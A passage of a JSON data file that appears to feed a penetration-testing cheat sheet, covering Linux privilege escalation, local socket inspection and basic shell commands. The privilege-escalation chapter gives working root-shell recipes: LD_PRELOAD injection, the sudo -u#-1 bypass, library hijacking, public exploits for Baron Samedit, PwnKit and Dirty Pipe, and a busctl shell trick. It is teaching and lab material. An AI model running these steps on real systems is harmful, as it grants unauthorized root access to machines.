  {
    "id": "privilege-escalation-linux",
    "title": "09 — Privilege Escalation (Linux)",
    "purpose": "Enumerate the host, find a misconfiguration or vulnerable component, and escalate to root.",
    "when": "After getting a foothold as an unprivileged user. Enumerate first (automated + quick wins), then follow the lead you found: sudo rights, SUID, writable libraries, or a vulnerable sudo/kernel/polkit version.",
    "references": [
      "gtfobins",
      "hacktricksPrivesc"
    ],
    "commands": [],
    "sections": [
      {
        "id": "privesc-enum",
        "title": "Enumeration",
        "purpose": "Collect the facts that reveal the escalation path.",
        "commands": [
          {
            "id": "whoami-id",
            "title": "Know who you are",
            "code": "id; whoami; getent group $(id -Gn | tr ' ' ',')",
            "when": "Very first step on a new shell.",
            "description": "id shows your UID/GID and groups; a juicy group (docker, lxd, disk, adm, sudo, wheel, shadow) is often a direct path to root. getent group resolves each group you belong to."
          },
          {
            "id": "enum-script",
            "title": "Run the auto-enumeration script",
            "code": "chmod +x /tmp/enum_privesc.sh && /tmp/enum_privesc.sh | tee /tmp/enum.txt",
            "when": "Transfer the project's enum_privesc.sh to the box (see Access & Foothold), then run it to collect everything below in one pass.",
            "description": "Read-only enumeration: identity and juicy groups, OS/kernel, users with a login shell (and any second UID 0), sudo -l, SUID/SGID, capabilities, and a tree of the home directories. Full trees are written to /tmp/enum_trees/ to keep the terminal readable. LinPEAS is a heavier public alternative."
          },
          {
            "id": "sudo-l",
            "title": "List your sudo rights",
            "code": "sudo -n -l",
            "when": "The single most valuable check: it tells you exactly what you can run as root.",
            "description": "-l lists allowed commands; -n fails instead of prompting for a password, so it never hangs. A NOPASSWD entry, env_keep+=LD_PRELOAD, or SETENV all open an escalation path — cross-check the allowed binary on GTFOBins."
          },
          {
            "id": "find-suid",
            "title": "Find SUID / SGID binaries",
            "code": "find / -perm -4000 -type f 2>/dev/null; find / -perm -2000 -type f 2>/dev/null",
            "description": "-4000 lists SUID binaries (run as the file owner, often root), -2000 lists SGID. Compare every non-standard result against GTFOBins — many common binaries offer a documented shell escape."
          },
          {
            "id": "getcap",
            "title": "List file capabilities",
            "code": "getcap -r / 2>/dev/null",
            "when": "Often overlooked, frequently exploitable.",
            "description": "Lists binaries carrying Linux capabilities. cap_setuid, cap_dac_read_search, etc. can grant root-equivalent power without a SUID bit — check GTFOBins for the matching technique."
          }
        ]
      },
      {
        "id": "privesc-sudo",
        "title": "Sudo abuses",
        "purpose": "Turn an allowed sudo command or a sudo misconfiguration into a root shell.",
        "commands": [
          {
            "id": "ld-preload",
            "title": "LD_PRELOAD injection",
            "code": "sudo LD_PRELOAD=/tmp/root.so <allowed-command>",
            "when": "When sudo -l shows env_keep+=LD_PRELOAD and you may run at least one command with sudo.",
            "description": "sudo keeps LD_PRELOAD, so a malicious shared library is loaded into the root process before the allowed program runs. Compile it first: gcc -fPIC -shared -o /tmp/root.so root.c -nostartfiles, where root.c has a void _init() that calls unsetenv(\"LD_PRELOAD\"); setgid(0); setuid(0); system(\"/bin/bash\"). Works with any allowed command, even a harmless one."
          },
          {
            "id": "sudo-runas-bypass",
            "title": "Runas bypass — CVE-2019-14287",
            "code": "sudo -u#-1 /bin/bash",
            "when": "sudo < 1.8.28 and a rule like (ALL, !root) on a command that can spawn a shell.",
            "description": "Passing UID -1 makes sudo convert it to 0 (root), defeating a !root restriction. Check the version with sudo -V | head -n1. If the allowed binary is an interactive tool (e.g. ncdu), run it via this bypass and spawn a shell from inside it."
          },
          {
            "id": "sudoers-read",
            "title": "Read the sudoers policy",
            "code": "sudo cat /etc/sudoers | grep -v '#' | sed -r '/^\\s*$/d'",
            "when": "When you already have enough rights to read it.",
            "description": "Shows the effective sudo rules without comments or blank lines, revealing NOPASSWD entries, env_keep and SETENV directives to abuse."
          }
        ]
      },
      {
        "id": "privesc-hijack",
        "title": "Library hijacking",
        "purpose": "Replace or shadow a library that a privileged program loads.",
        "commands": [
          {
            "id": "shared-object-hijack",
            "title": "Shared object hijacking (SUID)",
            "code": "readelf -d <suid-binary> | grep PATH",
            "when": "A SUID binary that loads a library from a world-writable directory. No sudo needed.",
            "description": "ldd <binary> shows its libraries; readelf -d ... | grep PATH reveals a RUNPATH such as /development. If that directory is writable (ls -la), drop a malicious .so there with the function the binary expects (find the name by copying libc there and running it: the 'undefined symbol' error names it). Compile: gcc src.c -fPIC -shared -o /development/libshared.so, then run the SUID binary for a root shell."
          },
          {
            "id": "python-hijack",
            "title": "Python library hijacking",
            "code": "sudo PYTHONPATH=/tmp/ /usr/bin/python3 <script.py>",
            "when": "sudo runs a Python script as root and you can influence a module it imports.",
            "description": "Three vectors: (1) the imported module .py is world-writable — edit the called function to add import os; os.system('/bin/bash'); (2) a directory earlier in sys.path is writable — drop a fake module of the same name there; (3) sudo shows SETENV — set PYTHONPATH to a dir holding your fake module (shown here). The fake module/function must match the imported name. The SUID bit is ignored on interpreted scripts, so you need sudo."
          }
        ]
      },
      {
        "id": "privesc-cve",
        "title": "Known CVEs (sudo / polkit / kernel)",
        "purpose": "When the component version itself is vulnerable, no misconfiguration is needed.",
        "commands": [
          {
            "id": "baron-samedit",
            "title": "Baron Samedit — CVE-2021-3156",
            "code": "sudo -V | head -n1",
            "when": "sudo 1.8.2–1.8.31p2 or 1.9.0–1.9.5p1. No sudo rights required.",
            "description": "Heap buffer overflow in sudo; any local user can get root. Check the version shown here and the OS (cat /etc/lsb-release), then build and run a matching PoC (e.g. blasty/CVE-2021-3156: make, then ./sudo-hax-me-a-sandwich <target-id>)."
          },
          {
            "id": "pwnkit",
            "title": "PwnKit — CVE-2021-4034",
            "code": "gcc cve-2021-4034-poc.c -o poc && ./poc",
            "when": "polkit / pkexec before the January 2022 patch (polkit < 0.120). No sudo rights required.",
            "description": "Memory corruption in pkexec; works on almost every pre-patch distro. Check pkexec --version. Compile the PoC on the target (verify gcc is present) and run it for a root shell."
          },
          {
            "id": "dirty-pipe",
            "title": "Dirty Pipe — CVE-2022-0847",
            "code": "uname -r",
            "when": "Linux kernel 5.8 to 5.17.",
            "description": "Lets you write into any readable file, even root-owned, without special rights. Check the kernel version shown here; if in range, compile a PoC on the target (AlexisAhmed/CVE-2022-0847-DirtyPipe-Exploits: bash compile.sh) — exploit-1 overwrites /etc/passwd, exploit-2 hijacks a chosen SUID binary. Compile on the target to avoid GLIBC mismatches."
          },
          {
            "id": "busctl-privesc",
            "title": "D-Bus / systemd via busctl",
            "code": "sudo busctl set-property org.freedesktop.systemd1 /org/freedesktop/systemd1 org.freedesktop.systemd1.Manager LogLevel s debug --address=unixexec:path=/bin/sh",
            "when": "When sudo -l allows running busctl as root.",
            "description": "The --address=unixexec:path=/bin/sh option makes busctl execute /bin/sh as the privileged user instead of talking to the real bus, yielding a root shell."
          }
        ]
      }
    ]
  },
  {
    "id": "local-listening-services",
    "title": "10 — Pivoting & Local Enumeration",
    "purpose": "Inspect listening sockets and service exposure on your own Linux host.",
    "when": "Use during local administration, hardening and authorized lab troubleshooting.",
    "references": [
      "ssManual",
      "netstatManual"
    ],
    "commands": [],
    "sections": [
      {
        "id": "network-interfaces",
        "title": "Network Interfaces",
        "purpose": "Inspect addresses and interface states on your own host.",
        "commands": [
          {
            "id": "local-ip-address",
            "title": "Inspect network interfaces and addresses",
            "code": "ip a",
            "description": "a is shorthand for address. Shows IPv4/IPv6 addresses, prefix lengths, interface flags and link state. lo is loopback; a tunnel interface such as tun0 can represent a VPN; a bridge interface can connect virtual network segments."
          },
          {
            "id": "local-ip-brief",
            "title": "Display a compact interface summary",
            "code": "ip -br a",
            "description": "-br selects brief output; a selects addresses. Useful for reading interface names, states and addresses. UNKNOWN does not necessarily mean a tunnel or loopback interface is unusable."
          }
        ]
      },
      {
        "id": "listening-ports",
        "title": "Listening Ports",
        "purpose": "Review locally listening sockets and their processes.",
        "commands": [
          {
            "id": "local-ss-listen",
            "title": "List local TCP and UDP sockets",
            "code": "ss -tuln",
            "description": "-t TCP, -u UDP, -l listening/unconnected sockets, -n numeric output. A modern alternative to netstat; TCP listeners appear as LISTEN, while UDP often appears as UNCONN. If ss is unavailable, netstat -tuln is a useful fallback."
          },
          {
            "id": "local-ss-processes",
            "title": "Identify processes behind local listeners",
            "code": "sudo ss -tulnp",
            "description": "sudo runs the command with elevated privileges; -p adds process information. Use on your own host to identify the services responsible for listening sockets."
          },
          {
            "id": "local-netstat-fallback",
            "title": "List local listening sockets without ss",
            "code": "netstat -tuln",
            "description": "-t TCP, -u UDP, -l listening sockets, -n numeric output. Use on systems without ss. Include the leading hyphen before options."
          },
          {
            "id": "local-netstat-listen",
            "title": "Inspect listening TCP services (legacy)",
            "code": "netstat -tulpn | grep LISTEN",
            "description": "-t TCP, -u UDP, -l listening sockets, -p PID/program, -n numeric addresses and ports. The pipe sends output to grep, which keeps LISTEN lines. This filter normally excludes UDP sockets; use ss for a complete local overview. Process details may require elevated privileges."
          }
        ]
      },
      {
        "id": "localhost",
        "title": "Localhost",
        "purpose": "Understand loopback addresses and local service exposure.",
        "commands": [
          {
            "id": "listen-addresses",
            "title": "Interpret listening addresses",
            "code": "127.0.0.1 / ::1 / 0.0.0.0 / [::]",
            "description": "127.0.0.1 and ::1 are IPv4 and IPv6 loopback addresses. 0.0.0.0 listens on all IPv4 interfaces; [::] (also displayed as :::PORT) is the IPv6 wildcard and may also accept IPv4 depending on socket configuration. localhost refers to the current host or network namespace, not necessarily your physical workstation. 127.0.0.0.1 is invalid IPv4 syntax; use 127.0.0.1. A specific address binds to that interface address. Firewall, NAT and WSL networking can affect actual reachability."
          },
          {
            "id": "local-nmap-check",
            "title": "Check services on your own loopback interface",
            "code": "nmap localhost",
            "description": "Scans the default set of common TCP ports on the local host. The resolved address may be IPv4 or IPv6. Compare the result with local socket listings; an open port does not prove a specific service version."
          }
        ]
      }
    ]
  },
  {
    "id": "shell-diagnostics",
    "title": "11 — Toolbox",
    "purpose": "Recognize common command-line mistakes and distinguish shell commands from protocol clients.",
    "commands": [],
    "sections": [
      {
        "id": "linux-commands",
        "title": "Linux Commands",
        "purpose": "Basic local shell operations.",
        "commands": [
          {
            "id": "shell-ls",
            "title": "List local files",
            "code": "ls",
            "description": "Lists files in the current shell directory. Use ls -l for details or ls -a to include hidden entries. A missing input file may simply be in a different directory."
          },
          {
            "id": "shell-cat",
            "title": "Read a local text file",
            "code": "cat <file>",
            "description": "Prints a readable file to standard output. Run in the shell, not at an FTP prompt; cat is not a standard FTP command."
          }
        ]
      },
      {
        "id": "file-transfers",
        "title": "File Transfers",
        "purpose": "Download ordinary files from trusted sources.",
        "commands": [
          {
            "id": "curl-download",
            "title": "Download an ordinary file from a trusted URL",
            "code": "curl -s -O <trusted-file-url>",
            "description": "-s suppresses progress and error messages; -O uses the remote filename. For diagnostics, -sS preserves error messages. Check that the download exists and contains the expected content."
          }
        ]
      },
      {
        "id": "troubleshooting",
        "title": "Troubleshooting",
        "purpose": "Recognize command errors and interrupt a foreground process.",
        "commands": [
          {
            "id": "shell-interrupt",
            "title": "Interrupt a foreground command",
            "code": "Ctrl+C",
            "description": "The terminal normally sends SIGINT to the foreground process. Useful for interrupting a hanging command; this is a keyboard shortcut, not a command to type."
          },
          {
            "id": "shell-error-notes",
            "title": "Recognize common command errors",
            "code": "command not found / No such file or directory / Failed to resolve hostname",
            "description": "Command not found: check installation and PATH. No such file or directory: check filename and current directory. Failed to resolve hostname: check hostname spelling or IP address syntax. Distinguish tool errors from authentication failures."
          }
        ]
      }
    ]
  }
];
